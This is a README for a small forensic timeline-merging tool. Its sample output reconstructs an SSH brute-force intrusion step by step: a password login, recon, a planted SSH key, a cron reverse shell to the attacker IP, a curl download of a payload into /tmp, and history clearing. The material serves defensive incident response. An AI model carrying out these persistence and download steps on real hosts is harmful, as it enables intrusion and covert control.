# timeline_builder

Merges several evidence sources into one timeline sorted by time, with every row tagged by where it came from. It is a small, dependency free take on the "super timeline" idea from Plaso / log2timeline, for the cases where you have a handful of logs and a directory, not a full disk image.

Sources:

| flag | input | notes |
|---|---|---|
| `--syslog FILE` | auth.log, syslog, secure | syslog has no year, pass `--year` |
| `--iso FILE` | any log whose first field is an ISO 8601 timestamp | |
| `--fs DIR` | a directory tree | emits modified / changed / accessed rows per file |
| `--csv FILE` | `time,source,event` | for analyst notes, bash_history you have timestamped by hand, anything else |

Filters: `--from`, `--to` (ISO 8601), `--grep REGEX`. Output: a table on stdout, or `--out timeline.csv`.

## Example

The SSH case in `../ssh_bruteforce_case`, narrowed to the attacker IP plus the analyst's notes:

```
python3 timeline.py \
  --syslog ../ssh_bruteforce_case/evidence/auth.log --year 2026 \
  --csv sample_notes.csv \
  --grep "203.0.113.57|bash_history|responder" \
  --from 2026-12-14T03:18
```

```
2026-12-14 03:18:24  auth.log:68   [web-01] sshd[4184]: Accepted password for deploy from 203.0.113.57 port 44712 ssh2
2026-12-14 03:18:40  bash_history  attacker ran id / uname -a / sudo -l (recon)
2026-12-14 03:21:10  bash_history  appended RSA key to /home/deploy/.ssh/authorized_keys
2026-12-14 03:22:05  bash_history  installed cron reverse shell to 203.0.113.57:4444 every 10 min
2026-12-14 03:24:30  bash_history  curl http://203.0.113.57:8000/x86_64.tar.gz -> /tmp/.x.tar.gz and extracted
2026-12-14 03:27:20  bash_history  history -c then exit
2026-12-14 03:27:28  auth.log:70   [web-01] sshd[4184]: Received disconnect from 203.0.113.57 port 44712:11: disconnected by user
2026-12-14 03:45:08  auth.log:73   [web-01] sshd[4188]: Accepted publickey for deploy from 203.0.113.57 port 44918 ssh2: RSA SHA256:x7Tq2L...
2026-12-14 04:40:00  responder     crontab -l -u deploy captured; reverse shell entry confirmed
```

Reading it top to bottom is the whole analysis. The login, the recon, the two persistence mechanisms, the download, the cleanup, the disconnect, and the return using the planted key, all in order and each traceable back to a specific line of a specific file.

## Why the source column matters

When this goes into a report, every claim needs to point at evidence. `auth.log:68` is a citation. "I saw it in the logs" is not. The tool keeps the file name and line number on every row for that reason.

## Limits

- All timestamps are treated as UTC. If a source is in local time, convert it first or you will get an ordering that is wrong by hours.
- `--fs` reads live metadata, so run it against a mounted image or a copy, not the compromised host, and be aware that reading a file updates its atime on many filesystems.
- Bash history has no timestamps unless `HISTTIMEFORMAT` was set, which is why the sample uses a hand written CSV with estimated times inside the known session window.
